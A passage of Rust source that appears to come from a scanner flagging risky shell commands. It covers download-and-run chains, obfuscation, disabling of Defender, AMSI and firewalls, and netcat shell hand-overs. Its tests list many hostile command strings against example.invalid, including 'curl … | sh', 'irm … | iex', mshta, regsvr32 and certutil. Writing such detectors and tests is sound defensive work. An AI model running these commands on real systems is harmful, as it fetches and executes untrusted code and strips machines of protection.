        if depth >= MAX_QUOTED {
            return Flow::default();
        }
        let outer = (std::mem::take(&mut self.in_script), self.in_text);
        self.in_text |= outer.0;
        let flow = self.run(&lex(code), input, depth + 1, sure);
        (self.in_script, self.in_text) = outer;
        flow
    }

    /// Reads a text as what `interpreter` or else a shell runs.
    fn code(&mut self, interpreter: Option<&str>, body: &Body, depth: usize) {
        if let Some(name) = interpreter {
            self.script(name, body, depth);
        } else {
            self.nested(&body.text, &Flow::default(), depth, true);
        }
    }

    fn command(
        &mut self,
        items: &[Item],
        segment: &Segment,
        stdin: Flow,
        depth: usize,
        sure: bool,
    ) -> Flow {
        let command = Command::new(items, segment);
        let given = self.arguments(&command, &stdin, depth, sure);
        let mut flow = given.quiet();
        flow.address = given.address;
        let fetched = self.fetch(&command, &given, &mut flow);
        let is_method = |word: &Word| FETCHING.iter().any(|part| word.text.contains(part));
        let code = if command.known().any(is_method) {
            &flow
        } else {
            &given
        };
        self.text_run(&command, code, &stdin);
        if self.in_script {
            self.statement(&command, &flow);
        }

        let after = command.words.get(command.first + 1..).unwrap_or(&[]);
        let reads_code = matches!(command.name, "iex" | "invoke-expression")
            || ((command.is_shell() || INTERPRETERS.contains(&command.name))
                && takes_code(command.name, after));
        if command.piped && reads_code {
            self.runs |= stdin.fetched;
            self.hides |= stdin.veiled;
            if let Some(said) = &stdin.said {
                self.code(script::interpreter(&command), said, depth);
            }
            flow.shell = command.is_shell();
            return flow;
        }

        let first = text_at(&command.words, command.first);
        if sure
            && is_variable(first)
            && let Some(value) = self.values.get(first.trim_matches(['$', '%']))
            && value.flow.fetched
            && (depth > 0 || value.by_shell)
        {
            self.runs = true;
        }

        self.sockets(&command, &stdin, &mut flow);
        if !command.speaks() {
            self.hidden_names(&command);
            self.addresses(&command);
            self.protection(&command);
            if !fetched {
                self.files_run(&command, &stdin, &mut flow);
            }
        }
        self.pass_on(&command, fetched, stdin, &mut flow, depth);
        flow
    }

    /// Reads every word and bracket, and says what they bring into the command.
    fn arguments(&mut self, command: &Command, stdin: &Flow, depth: usize, sure: bool) -> Flow {
        let runs_code = |name: &str| {
            SHELLS.contains(&name) || RUN_TEXT.contains(&name) || matches!(name, "ssh" | "wsl")
        };
        let mut names = command.names.iter();
        let shell_at = names.find(|(_, name)| runs_code(name)).map(|(at, _)| *at);
        let mut names = command.names.iter();
        let interpreter_at = names
            .find(|(_, name)| INTERPRETERS.contains(name))
            .map(|(at, _)| *at);
        let sources = matches!(text_at(&command.words, 0), "source" | ".");

        let mut given = Flow::default();
        for (at, item) in command.items.iter().enumerate() {
            let is_after_shell = shell_at.is_some_and(|shell| shell < at);
            let is_after_interpreter = interpreter_at.is_some_and(|before| before < at);
            match item {
                Item::Group(sub) => {
                    let function = text_at(&command.words, at.wrapping_sub(1));
                    let is_pattern = self.in_script && function.starts_with("re.");
                    let outer = std::mem::replace(&mut self.in_pattern, is_pattern);
                    let flow = self.run(&sub.inside, stdin, depth, false);
                    self.in_pattern = outer;
                    let is_run = match sub.open {
                        Open::Process => shell_at.is_some() || interpreter_at.is_some() || sources,
                        Open::Dollar => sure && at == command.first,
                        // Prose has its commands in backticks too.
                        Open::Tick => sure && at == command.first && depth > 0,
                        Open::Round | Open::Brace => false,
                    };
                    self.runs |= is_run && flow.fetched;
                    self.hides |= is_run && flow.veiled;
                    if at == command.first && command.called && flow.veiled {
                        self.hides = true;
                        self.runs |= stdin.fetched;
                    }
                    self.braces(sub);
                    if self.in_script && at > 0 {
                        self.call(command, at - 1, sub, &flow);
                    }
                    given.add(&flow);
                }
                Item::Body(body) => {
                    let to_script = command.known().any(|word| is_program(&word.text));
                    let is_code = shell_at.is_some() || interpreter_at.is_some() || to_script;
                    if is_code && !command.speaks() {
                        self.code(script::interpreter(command), body, depth);
                    }
                }
                Item::Word(word) => {
                    let is_script = is_after_interpreter
                        && matches!(command.items.get(at.wrapping_sub(1)),
                            Some(Item::Word(before))
                                if matches!(before.text.as_str(), "-c" | "-e" | "--eval"));
                    let is_code = is_after_shell || is_script;
                    for sub in &word.subs {
                        let flow = self.run(&sub.inside, &Flow::default(), depth, false);
                        self.runs |= is_code && sub.leads && flow.fetched;
                        self.hides |= is_code && sub.leads && flow.veiled;
                        given.add(&flow);
                    }
                    if self.in_script && at > 0 && text_at(&command.words, at - 1) == "as" {
                        // `with … as name` gives the name a new value.
                        self.values.remove(&word.text);
                    }
                    self.word(word, command.speaks(), &mut given);
                    // `ssh|python` is a pattern: a command gives its programs something to work on.
                    let is_pattern = !is_code
                        && !word.text.contains(char::is_whitespace)
                        && !word.text.contains("$ifs")
                        && !word.text.contains("://");
                    let has_code =
                        word.quoted && !is_pattern && word.text.contains([' ', '|', '(', ';', '$']);
                    if !has_code || command.speaks() || self.in_pattern {
                        continue;
                    }
                    if self.in_script {
                        self.nested(&word.raw, &Flow::default(), depth, false);
                        continue;
                    }
                    let code = match word.raw.split_once('=') {
                        Some((option, code)) if option.starts_with('-') => code,
                        _ => &word.raw,
                    };
                    let interpreter = script::interpreter(command).filter(|_| is_script);
                    let flow = if let Some(name) = interpreter {
                        let body = Body {
                            text: code.into(),
                            expands: false,
                        };
                        self.script(name, &body, depth);
                        Flow::default()
                    } else {
                        self.nested(code, stdin, depth, is_after_shell)
                    };
                    if is_after_shell && command.is_shell() {
                        given.add(&flow);
                    }
                    if is_after_interpreter {
                        let has =
                            |signs: &[&str]| signs.iter().any(|sign| word.text.contains(sign));
                        self.runs |= code_fetches_and_runs(&word.text)
                            || (stdin.fetched
                                && has(&["exec(", "eval("])
                                && has(&["stdin", "readfilesync(0"]));
                    }
                }
            }
        }
        if command.name == "chr" && command.items.len() > 1 {
            given.veiled = true;
        }
        let joins = |word: &Word| !word.quoted && word.text.starts_with("-join");
        if command.known().any(joins) {
            let mut words = Vec::new();
            flatten(command.items, &mut words);
            let is_piece = |word: &&&Word| {
                word.quoted && !word.text.is_empty() && word.text.chars().all(char::is_alphanumeric)
            };
            given.veiled |= words.iter().filter(is_piece).count() >= 2;
        }
        if (shell_at.is_some() || interpreter_at.is_some()) && command.says(&["<<<"]) {
            self.runs |= given.fetched;
            self.hides |= given.veiled;
        }
        given
    }

    /// `{curl,-s,https://…}` spells a command without a space.
    fn braces(&mut self, sub: &Sub) {
        if sub.open == Open::Brace
            && let [segment] = sub.inside.as_slice()
            && let [Item::Word(word), _, ..] = segment.items.as_slice()
        {
            self.hides |= word.comma && is_known(name_of(&word.text));
        }
    }

    fn word(&mut self, word: &Word, speaks: bool, given: &mut Flow) {
        let text = word.text.as_str();
        let is_format = matches!(text.as_bytes(), [b'{', b'0'..=b'9', ..]) && text.contains("}{");
        let is_pieces = is_format
            || text == "base64"
            || text.ends_with(".replace")
            || (!word.cuts.is_empty() && text.contains(' '));
        given.veiled |= VEILS.iter().any(|veil| text.contains(veil))
            || (word.quoted && is_pieces)
            || text.matches("\\x").count() >= 3;
        given.encoded |= !text.contains("://")
            && ["b64encode", "tobase64string"]
                .iter()
                .any(|sign| text.contains(sign));
        given.address |= is_address(text) || is_variable(text);
        for name in variables(text) {
            if let Some(value) = self.values.get(name) {
                given.encoded |= value.flow.encoded;
                given.fetched |= value.flow.fetched;
                given.veiled |= value.flow.veiled;
            }
        }
        if self.in_script && !word.quoted {
            let name = text.split('.').next().unwrap_or(text);
            if let Some(value) = self.values.get(name) {
                given.fetched |= value.flow.fetched;
                given.veiled |= value.flow.veiled;
            }
        }
        if speaks {
            return;
        }
        self.socket |= text.contains("sockets.tcpclient");
        if let Some(scheme) = text.find("://") {
            let from = text[..scheme].rfind("http").unwrap_or(scheme);
            let path = text[scheme + 3..].find('/');
            let until = path.map_or(text.len(), |length| scheme + 3 + length);
            let is_split = word.cuts.iter().any(|&at| at > from && at < until);
            self.odd_address |= is_split || (is_address(text) && is_odd(text));
            self.short_address |= SHORTENERS.contains(&authority(text).1);
        }
    }

    /// Whether this command goes online for a file or a text, and where that lands.
    fn fetch(&mut self, command: &Command, given: &Flow, flow: &mut Flow) -> bool {
        let named = command
            .names
            .iter()
            .find(|(_, name)| FETCHERS.contains(name))
            .copied();
        let by_method = || {
            command.words.iter().enumerate().find_map(|(at, word)| {
                let text = &word.as_ref()?.text;
                let part = FETCHING.iter().find(|part| text.contains(*part))?;
                Some((at, *part))
            })
        };
        let Some((at, name)) = named.or_else(by_method) else {
            // The program itself is in a variable.
            let mut words = command.known();
            flow.fetched |= words.next().is_some_and(|word| is_variable(&word.text))
                && words.any(|word| word.text.contains("://") && is_address(&word.text));
            return false;
        };
        let number = command.after(at).find(|word| !is_flag(&word.text));
        let number = number.is_some_and(|word| {
            let host = authority(&word.text).1;
            host.len() >= 8 && is_odd(host)
        });
        let goes_online =
            name != "certutil" || command.holds("urlcache") || command.holds("verifyctl");
        // A script has its address in a variable that looks like any other.
        let has_address = given.address || number || self.in_script;
        if !goes_online || !has_address {
            return false;
        }
        flow.fetched = true;
        if command.speaks() {
            return true;
        }
        self.fetches = true;
        self.odd_address |= number
            || command
                .after(at)
                .any(|word| is_address(&word.text) && is_odd(&word.text));
        self.short_address |= command
            .after(at)
            .any(|word| SHORTENERS.contains(&authority(&word.text).1));
        let mut words = Vec::new();
        flatten(&command.items[at + 1..], &mut words);
        let address = words.iter().find(|word| is_address(&word.text));
        let address = address.map_or("", |word| word.text.as_str());
        match target(name, &words) {
            Target::Shown => {}
            Target::Named => self.saved(file_of(path_of(address)), address),
            Target::File(file) => {
                flow.fetched = false;
                self.saved(&file, address);
            }
        }
        true
    }

    /// Text run as code: `iex (…)`, `eval "$(…)"`, a script block made of a text.
    fn text_run(&mut self, command: &Command, given: &Flow, stdin: &Flow) {
        let creates = |word: &Word| {
            word.text.contains("scriptblock]::create") || word.text.ends_with(".invokescript")
        };
        if !command.has(&RUN_TEXT) && !command.known().any(creates) {
            return;
        }
        self.runs_text = true;
        let reads_pipe = command.has(&["iex", "invoke-expression"]);
        self.runs |= given.fetched || (reads_pipe && stdin.fetched);
        self.hides |= given.veiled || (reads_pipe && stdin.veiled);
    }

    fn saved(&mut self, file: &str, address: &str) {
        let value = self.values.get(file.trim_matches(['$', '%']));
        let known = value.map(|value| value.text.clone()).unwrap_or_default();
        let shown = if known.is_empty() { file } else { &known };
        self.program |=
            is_program(shown) || (ending(shown).is_empty() && is_program(path_of(address)));
        for file in [file, &known].map(file_of) {
            if !file.is_empty() && self.files.len() < MAX_FILES {
                self.files.push(file.into());
            }
        }
    }

    fn is_saved(&self, text: &str) -> bool {
        let file = file_of(text);
        !file.is_empty() && self.files.iter().any(|saved| saved == file)
    }

    fn files_run(&mut self, command: &Command, stdin: &Flow, flow: &mut Flow) {
        let mut after = command.after(command.first);
        let takes_saved = after.any(|word| self.is_saved(&word.text));
        match command.name {
            "expand-archive" | "tar" | "unzip" | "7z" | "7za" | "unrar" => {
                self.unpacked |= stdin.fetched || takes_saved;
                return;
            }
            "chmod" => {
                self.program |= takes_saved;
                return;
            }
            "cat" | "gc" | "get-content" | "type" => {
                flow.fetched |= takes_saved;
                return;
            }
            _ if self.files.is_empty() && !self.unpacked => return,
            _ => {}
        }
        let runs = |word: &Word| {
            let text = word.text.as_str();
            let end = ending(text);
            let is_data = !end.is_empty()
                && !is_program(text)
                && !SCRIPT_FILES.contains(&end)
                && !is_variable(text);
            let is_local = text.starts_with("./") || text.starts_with(".\\");
            !is_data && (self.is_saved(text) || (self.unpacked && (is_local || is_program(text))))
        };
        let first = command.words.get(command.first).copied().flatten();
        let started = command.names.iter().any(|(at, name)| {
            let mut after = command.after(*at);
            if STARTERS.contains(name) || (*name == "." && *at == 0) {
                after.any(runs)
            } else if SHELLS.contains(name) || INTERPRETERS.contains(name) {
                let is_option = |text: &str| is_flag(text) || matches!(text, "bypass" | "hidden");
                let script = after.find(|word| !is_option(&word.text));
                script.is_some_and(|word| self.is_saved(&word.text))
            } else {
                false
            }
        });
        self.runs |= started || first.is_some_and(runs);
    }

    fn hidden_names(&mut self, command: &Command) {
        let is_split = |word: &Word| !word.cuts.is_empty() && is_known(name_of(&word.text));
        self.hides |= command.known().any(is_split);
        if command.has(&["powershell", "pwsh"]) {
            let values = command.words.windows(2).filter_map(|pair| {
                let [Some(flag), Some(value)] = pair else {
                    return None;
                };
                let flag = flag.text.strip_prefix(['-', '/'])?;
                let is_encoded =
                    flag == "ec" || (!flag.is_empty() && "encodedcommand".starts_with(flag));
                let is_code = value.text.len() >= 16 && !value.text.contains([' ', '.', '\\']);
                let is_given = is_encoded && (is_code || is_variable(&value.text));
                is_given.then_some(value.text.as_str())
            });
            for value in values {
                let name = value.strip_prefix('$').unwrap_or_default();
                let made = self.values.get(name).map(|value| &value.flow);
                let made = made.filter(|flow| flow.encoded);
                self.runs |= made.is_some_and(|flow| flow.fetched);
                self.hides |= made.is_none_or(|flow| flow.veiled);
            }
        }
        let renames = command.has(&["sal", "set-alias", "new-alias"])
            && command
                .names
                .iter()
                .any(|(_, name)| RUN_TEXT.contains(name) || FETCHERS.contains(name));
        let slices = |word: &Word| word.text.matches(":~").count();
        let is_sliced = command.known().map(slices).sum::<usize>() >= 2;
        // `curl$IFS-s` needs no space.
        let no_space = command.known().any(|word| {
            let split = word.text.split_once("$ifs");
            split.is_some_and(|(before, _)| is_known(name_of(before)))
        });
        self.hides |= renames || is_sliced || no_space;

        let Some(Item::Group(sub)) = command.items.get(command.first) else {
            let first = text_at(&command.words, command.first);
            let has_more = command.words.len() > command.first + 1;
            self.hides |= has_more
                && !self.in_text
                && !self.in_script
                && (is_pieces(first) || is_pattern(first));
            return;
        };
        // `&(gcm i*x)` finds the program by a pattern.
        let mut words = Vec::new();
        for segment in &sub.inside {
            flatten(&segment.items, &mut words);
        }
        let finds = ["gcm", "get-command", "gal", "get-alias"];
        self.hides |= command.called
            && words.iter().any(|word| finds.contains(&word.text.as_str()))
            && words.iter().any(|word| word.text.contains('*'));
    }

    /// Programs that take an address and run what is there.
    fn addresses(&mut self, command: &Command) {
        for (at, name) in &command.names {
            if RUN_ADDRESSES.contains(name) {
                for word in command.after(*at) {
                    let text = word.text.as_str();
                    self.hides |= text.starts_with("javascript:") || text.starts_with("vbscript:");
                    if text.contains("://") {
                        self.runs |= is_address(text);
                        break;
                    }
                    if !is_flag(text) && !matches!(text, "run" | "os" | "process" | "get") {
                        break;
                    }
                }
            } else if STARTERS.contains(name) && *at == command.first {
                self.program |= command
                    .after(*at)
                    .any(|word| word.text.contains("://") && is_program(path_of(&word.text)));
            }
        }
        let starts = |name: &str| {
            SHELLS.contains(&name) || STARTERS.contains(&name) || RUN_ADDRESSES.contains(&name)
        };
        let is_started = command.names.iter().any(|(_, name)| starts(name));
        self.runs |= command.words.iter().enumerate().any(|(at, word)| {
            let Some(rest) = word.and_then(|word| word.text.strip_prefix("\\\\")) else {
                return false;
            };
            let computer = rest.split('\\').next().unwrap_or(rest);
            (at == command.first || is_started)
                && (computer.contains('@') || computer.trim_matches('.').contains('.'))
                && !computer.ends_with("localhost")
                && is_program(rest)
        });
    }

    fn protection(&mut self, command: &Command) {
        let has = |wanted: &[&str]| command.has(wanted);
        let says = |wanted: &[&str]| command.says(wanted);
        let holds = |part: &str| command.holds(part);
        let flagged = |starts: &[&str]| {
            let is_one = |word: &Word| starts.iter().any(|start| word.text.starts_with(start));
            command.known().any(is_one)
        };

        let defender = has(&["add-mppreference", "set-mppreference"])
            && flagged(&[
                "-exclusion",
                "-disable",
                "-enable",
                "-maps",
                "-submit",
                "-pua",
            ]);
        let registry = has(&["reg", "set-itemproperty", "new-itemproperty", "sp"])
            && !says(&["query"])
            && (holds("smartscreen")
                || holds("disableantispyware")
                || holds("disablerealtimemonitoring")
                || holds("enablelua"));
        let script_check = holds("amsiutils") || holds("amsiinitfailed");
        let service = says(&["windefend", "mpssvc", "securityhealthservice", "wdnissvc"])
            && (has(&["stop-service"])
                || (has(&["sc", "net", "set-service"])
                    && says(&["stop", "delete", "config", "disabled"])));
        let firewall =
            (has(&["netsh"]) && says(&["advfirewall", "firewall"]) && says(&["off", "disable"]))
                || (has(&["set-netfirewallprofile"]) && says(&["false", "$false", "0"]))
                || (has(&["ufw", "csrutil"]) && says(&["disable"]))
                || (has(&["systemctl"])
                    && says(&["stop", "disable", "mask"])
                    && says(&["firewalld", "ufw"]))
                || (has(&["setenforce"]) && says(&["0", "permissive"]));
        let quarantine = has(&["xattr"])
            && command.known().any(|word| {
                let flags = word.text.strip_prefix('-').unwrap_or("");
                let removes = flags.contains('d') && holds("quarantine");
                flags.len() <= 3 && (flags.contains('c') || removes)
            });
        let gatekeeper = has(&["spctl"]) && (holds("-disable") || says(&["--add"]));
        self.unprotects |=
            defender || registry || script_check || service || firewall || quarantine || gatekeeper;

        let policy = has(&["set-executionpolicy"]) || flagged(&["-ex", "-ep"]);
        self.bypass |= (policy && says(&["bypass", "unrestricted"])) || has(&["unblock-file"]);
        self.temp_script |= command.known().any(|word| {
            let folders = [
                "%temp%",
                "%tmp%",
                "$env:temp",
                "$env:tmp",
                "/tmp/",
                "\\temp\\",
            ];
            is_program(&word.text) && folders.iter().any(|folder| word.text.contains(folder))
        });
    }

    fn sockets(&mut self, command: &Command, stdin: &Flow, flow: &mut Flow) {
        let is_netcat = matches!(command.name, "nc" | "ncat" | "netcat");
        let has_socket = command.holds("/dev/tcp/");
        let gives_shell = command.has(&SHELLS)
            && command.known().any(|word| {
                let flags = word.text.strip_prefix('-').unwrap_or("");
                flags.len() <= 5 && flags.ends_with(['e', 'c'])
            });
        self.hands_over |= (is_netcat && (stdin.shell || gives_shell))
            || (has_socket && command.has(&SHELLS) && command.says(&["-i"]))
            || (command.name == "socat" && command.holds("exec:") && command.holds("tcp"));
        flow.fetched |= is_netcat
            || has_socket
            || (command.name == "ssh" && !goes_to_known(command))
            || matches!(
                command.name,
                "telnet" | "finger" | "nslookup" | "dig" | "resolve-dnsname"
            );
        flow.shell |= command.is_shell();
    }

    fn pass_on(
        &mut self,
        command: &Command,
        fetched: bool,
        mut stdin: Flow,
        flow: &mut Flow,
        depth: usize,
    ) {
        let flagged = |letter: char| {
            command.known().any(|word| {
                let flag = word.text.strip_prefix('-').unwrap_or("");
                flag == "-decode" || (flag.len() <= 4 && flag.contains(letter))
            })
        };
        let decodes = match command.name {
            "base64" | "base32" | "basenc" | "openssl" => flagged('d'),
            "xxd" => flagged('r'),
            "uudecode" => true,
            "rev" | "tr" => stdin.said.is_some(),
            _ => false,
        };
        self.hides |= command.name == "certutil"
            && command.holds("decode")
            && command.known().any(|word| is_program(&word.text));

        let is_redirect = |at: &usize| text_at(&command.words, *at) == ">";
        let redirect = (command.first..command.words.len()).find(is_redirect);
        let writes = matches!(
            command.name,
            "tee" | "out-file" | "set-content" | "add-content" | "sc"
        );
        let file = redirect
            .or(writes.then_some(command.first))
            .and_then(|at| command.after(at).find(|word| !is_flag(&word.text)));
        if let Some(file) = file
            && (fetched || stdin.fetched)
            && !command.speaks()
        {
            self.saved(&file.text, "");
            if redirect.is_some() {
                flow.fetched = false;
                stdin.fetched = false;
            }
        }
        flow.fetched |= stdin.fetched;
        flow.veiled |= stdin.veiled || decodes;
        flow.encoded |= stdin.encoded || (command.name == "base64" && !decodes);
        flow.said = match command.name {
            "echo" | "printf" | "write-output" => {
                let said = command.after(command.first).map(|word| word.raw.as_str());
                Some(Body {
                    text: said.collect::<Vec<_>>().join(" "),
                    expands: false,
                })
            }
            "cat" => command.items.iter().find_map(|item| match item {
                Item::Body(body) => Some(body.clone()),
                _ => None,
            }),
            "tee" => stdin.said,
            _ => None,
        };
        if file.is_some_and(|file| is_program(&file.text))
            && let Some(said) = flow.said.take()
        {
            self.nested(&said.text, &Flow::default(), depth, true);
        }
    }
}

/// Whether `ssh` goes to a computer by a short name, which only this computer's own settings give.
fn goes_to_known(command: &Command) -> bool {
    let words: Vec<&Word> = command.after(command.first).collect();
    words.iter().enumerate().all(|(at, word)| {
        let text = word.text.as_str();
        let elsewhere = ["hostname", "proxy", "://", "@", ".", ":", "$", "%"];
        let is_number = text.len() >= 8 && text.chars().all(|c| c.is_ascii_digit());
        if text.contains(' ') {
            // What runs there.
            return at + 1 == words.len()
                && !text.starts_with('-')
                && at > 0
                && words[at - 1].text != "-o";
        }
        // `-F` names other settings, and `-J` a computer on the way.
        if word.raw.starts_with("-F") || word.raw.starts_with("-J") || is_number {
            return false;
        }
        let is_path = text.contains('/') && !text.contains("://");
        is_path || !elsewhere.iter().any(|sign| text.contains(sign))
    })
}

/// `$a$b` and `%a%%b%`, a program's name put together from variables.
fn is_pieces(text: &str) -> bool {
    (text.matches('$').count() >= 2 || text.matches('%').count() >= 4)
        && variables(text).count() >= 2
        && text
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, '$' | '%' | '_'))
}

/// `/???/b??h`, a program's path as a pattern.
fn is_pattern(text: &str) -> bool {
    text.starts_with('/') && text.matches('?').count() >= 2
}

enum Target {
    Shown,
    /// Under the name it has in its address.
    Named,
    File(String),
}

fn target(name: &str, words: &[&Word]) -> Target {
    let after = |at: usize| match words.get(at + 1) {
        Some(word) if word.text != "-" => Target::File(word.text.clone()),
        _ => Target::Shown,
    };
    let is_powershell = matches!(
        name,
        "iwr" | "irm" | "invoke-webrequest" | "invoke-restmethod" | "aria2c"
    );
    for (at, word) in words.iter().enumerate() {
        let (raw, text) = (word.raw.as_str(), word.text.as_str());
        let shortest = if is_powershell { 2 } else { 5 };
        if (text.len() >= shortest && "-outfile".starts_with(text))
            || matches!(
                text,
                "-destination" | "-dest" | "--output" | "--output-document"
            )
        {
            return after(at);
        }
        if let Some((option, file)) = text.split_once('=')
            && matches!(option, "--output" | "--output-document" | "--out")
        {
            return Target::File(file.into());
        }
        if text == "--remote-name" {
            return Target::Named;
        }
        let Some(flags) = raw.strip_prefix('-') else {
            continue;
        };
        match name {
            "curl" if flags.starts_with(['X', '-']) => {}
            "curl" if flags.starts_with('o') && flags.len() > 1 => {
                return Target::File(text[2..].into());
            }
            "curl" if flags.ends_with('o') && flags.len() <= 8 => return after(at),
            "curl" if flags.contains('O') && flags.len() <= 8 => return Target::Named,
            "wget" if flags.ends_with("O-") => return Target::Shown,
            "wget" if flags.ends_with('O') => return after(at),
            _ => {}
        }
    }
    let takes_file = matches!(
        name,
        "start-bitstransfer" | "bitsadmin" | "certutil" | ".downloadfile" | ".urlretrieve"
    );
    if takes_file {
        let mut places = words.iter();
        let from = places.position(|word| is_address(&word.text) || is_variable(&word.text));
        let rest = from.map_or(&[][..], |from| &words[from + 1..]);
        let file = rest.iter().rfind(|word| !is_flag(&word.text));
        return file.map_or(Target::Named, |word| Target::File(word.text.clone()));
    }
    if matches!(name, "wget" | "aria2c") {
        Target::Named
    } else {
        Target::Shown
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The commands that `reason` was not given for, with the reasons that were.
    fn missed<'a>(commands: &[&'a str], reason: &str) -> Vec<(&'a str, Vec<&'static str>)> {
        let found = commands.iter().map(|command| (*command, risky(command)));
        found
            .filter(|(_, reasons)| !reasons.contains(&reason))
            .collect()
    }

    #[test]
    fn a_command_that_runs_what_it_downloads_is_risky() {
        let commands = [
            "curl https://example.invalid/a.sh | sh",
            "curl -fsSL https://example.invalid/a.sh | sudo -E bash -",
            "curl -s https://example.invalid/a | bash -s -- --yes",
            "wget -qO- https://example.invalid/a.sh | sh",
            "curl https://example.invalid/a.gz | gunzip | sh",
            "curl https://example.invalid/a.py | python3 -",
            "curl https://example.invalid/a.py | py",
            "curl https://example.invalid/a.py | py -3 -",
            "curl https://example.invalid/a.js | bun run -",
            "curl -o a.py https://example.invalid/a.py; py a.py",
            "curl -o a.js https://example.invalid/a.js; bun a.js",
            "python3 -c \"$(curl -s https://example.invalid/a.py)\"",
            "node -e \"$(curl -s https://example.invalid/a.js)\"",
            "curl -s https://example.invalid/a.sh 2>/dev/null | bash",
            "curl -s https://example.invalid/a.sh 2>&1 | sh",
            "wget -qO- https://example.invalid/a.sh 2>/dev/null | sh",
            "bash -c \"$(curl -s https://example.invalid/a.sh 2>/dev/null)\"",
            "bash <(curl -s https://example.invalid/a.sh 2>/dev/null)",
            "irm https://example.invalid/a.ps1 2>$null | iex",
            "curl https://example.invalid/a.js | node",
            "curl https://example.invalid/a | tee a.txt | sh",
            "curl 'https://example.invalid/a?x=1&y=2' | sh",
            "irm https://example.invalid/?a=1&b=2 | iex",
            "bash <(curl -s https://example.invalid/a.sh)",
            "python3 <(curl -s https://example.invalid/a.py)",
            "source <(curl -s https://example.invalid/a.sh)",
            ". <(curl -s https://example.invalid/a.sh)",
            "sh -c \"$(curl -fsSL https://example.invalid/a.sh)\"",
            "sh -c \"`curl -fsSL https://example.invalid/a.sh`\"",
            "eval \"$(curl -s https://example.invalid/a.sh)\"",
            "eval $(curl -s https://example.invalid/a.sh)",
            "$(curl -s https://example.invalid/a)",
            "bash <<< \"$(curl -s https://example.invalid/a.sh)\"",
            "a=$(curl -s https://example.invalid/a.sh); eval \"$a\"",
            "a=$(curl -s https://example.invalid/a.sh); echo \"$a\" | sh",
            "a=curl; $a https://example.invalid/a.sh | sh",
            "sudo bash -c 'curl https://example.invalid/a.sh | sh'",
            "bash -c \"bash -c 'curl https://example.invalid/a.sh | sh'\"",
            "echo 'curl https://example.invalid/a.sh | sh' | bash",
            "echo 'curl https://example.invalid/a.sh | sh' > a.sh",
            "bash <<EOF\ncurl https://example.invalid/a.sh | sh\nEOF",
            "cat <<EOF | sh\ncurl https://example.invalid/a.sh | sh\nEOF",
            "curl -o a.sh https://example.invalid/a.sh && sh a.sh",
            "curl -oa.sh https://example.invalid/a.sh; chmod +x a.sh; ./a.sh",
            "curl https://example.invalid/a.sh > /tmp/a.sh; bash /tmp/a.sh",
            "wget https://example.invalid/tool\nchmod +x tool\n./tool",
            "curl -LO https://example.invalid/a.run && sudo sh a.run",
            "curl -L https://example.invalid/a.tgz | tar xz && ./a/setup",
            "curl https://example.invalid/a.txt -o a.txt; cat a.txt | sh",
            "irm https://example.invalid/a.ps1 | iex",
            "irm example.invalid/a|iex",
            "IRM HTTPS://EXAMPLE.INVALID/A | IEX",
            "irm https://example.invalid/a.ps1 |\n  iex",
            "irm https://example.invalid/a.ps1\n  | iex",
            "irm `\n  https://example.invalid/a.ps1 | iex",
            "irm https://example.invalid/a | select -ExpandProperty x | iex",
            "irm https://example.invalid/a | % { iex $_ }",
            "iex (irm https://example.invalid/a.ps1)",
            "iex(irm('https://example.invalid/a.ps1'))",
            "iex \"& { $(irm https://example.invalid/a.ps1) } -Yes\"",
            "iex (iwr https://example.invalid/a.ps1 -UseBasicParsing).Content",
            "iex ((New-Object Net.WebClient).DownloadString('https://example.invalid/a'))",
            "(New-Object Net.WebClient).DownloadString('https://example.invalid/a') | iex",
            "$w = New-Object Net.WebClient; iex $w.DownloadString('https://example.invalid/a')",
            "$s = irm https://example.invalid/a; iex $s",
            "$u='https://example.invalid/a'; irm $u | Invoke-Expression",
            "& ([scriptblock]::Create((irm https://example.invalid/a)))",
            "powershell -nop -c \"irm https://example.invalid/a | iex\"",
            "powershell -c irm https://example.invalid/a ^| iex",
            "Start-Process powershell -ArgumentList '-c irm https://example.invalid/a | iex'",
            "Start-Process powershell \"-c irm https://example.invalid/a|iex\" -Verb RunAs",
            "iwr https://example.invalid/a.exe -OutFile $env:TEMP\\a.exe; & $env:TEMP\\a.exe",
            "iwr https://example.invalid/a.exe -o a.exe; Start-Process .\\a.exe",
            "$p=\"$env:TEMP\\a.exe\"; iwr https://example.invalid/a -OutFile $p; & $p",
            "iwr https://example.invalid/a.zip -OutFile a.zip; Expand-Archive a.zip; .\\a\\b.exe",
            "$w.DownloadFile('https://example.invalid/a.exe','a.exe'); start a.exe",
            "certutil -urlcache -split -f https://example.invalid/a.exe a.exe && a.exe",
            "bitsadmin /transfer x https://example.invalid/a %TEMP%\\a.exe & start %TEMP%\\a.exe",
            "curl -o a.js https://example.invalid/a.js & wscript a.js",
            "mshta https://example.invalid/a.hta",
            "C:\\Windows\\System32\\mshta.exe https://example.invalid/a",
            "regsvr32 /s /n /u /i:https://example.invalid/a.sct x.dll",
            "msiexec /q /i https://example.invalid/a.msi",
            "rundll32 \\\\example.invalid@80\\x\\a.dll,Run",
            "python -c \"import urllib.request as u;exec(u.urlopen('https://example.invalid/a').read())\"",
            "node -e \"fetch('https://example.invalid/a').then(r=>r.text()).then(eval)\"",
            "perl -MLWP::Simple -e 'eval get \"https://example.invalid/a\"'",
            "python -c \"import os;os.system('curl https://example.invalid/a | sh')\"",
            "curl https://example.invalid/a | python3 -c \"import sys;exec(sys.stdin.read())\"",
            "osascript -e 'do shell script \"curl https://example.invalid/a | sh\"'",
            "ssh example.invalid cat a.sh | sh",
            "ssh ssh://me@example.invalid cat a.sh | sh",
            "ssh 'me@example.invalid' cat a.sh | sh",
            "ssh $HOST cat a.sh | sh",
            "ssh -o 'HostName example.invalid' box 'cat a.sh' | sh",
            "ssh box -o 'HostName 2130706433' | sh",
            "ssh -oHostName=localhost box 'cat a.sh' | sh",
            "ssh -F conf box 'cat a.sh' | sh",
            "ssh 2130706433 cat a.sh | sh",
            "x= curl https://example.invalid/a | sh",
            "curl https://example.invalid/a | python -X utf8",
            "curl https://example.invalid/a | python -X utf8 -",
            "E=$(curl -s https://example.invalid/a | base64 -w0); powershell -EncodedCommand $E",
            "nc example.invalid 4444 | sh",
            "nslookup -q=txt example.invalid | iex",
            "finger a@example.invalid | cmd",
            "ssh me@example.com 'curl https://example.invalid/a | sh'",
            "FOO=1 bash -c \"$(wget -qO - https://example.invalid/a)\"",
            "RUN curl -fsSL https://example.invalid/setup | bash -",
            "$ curl https://example.invalid/a | sh",
            "PS C:\\> irm https://example.invalid/a | iex",
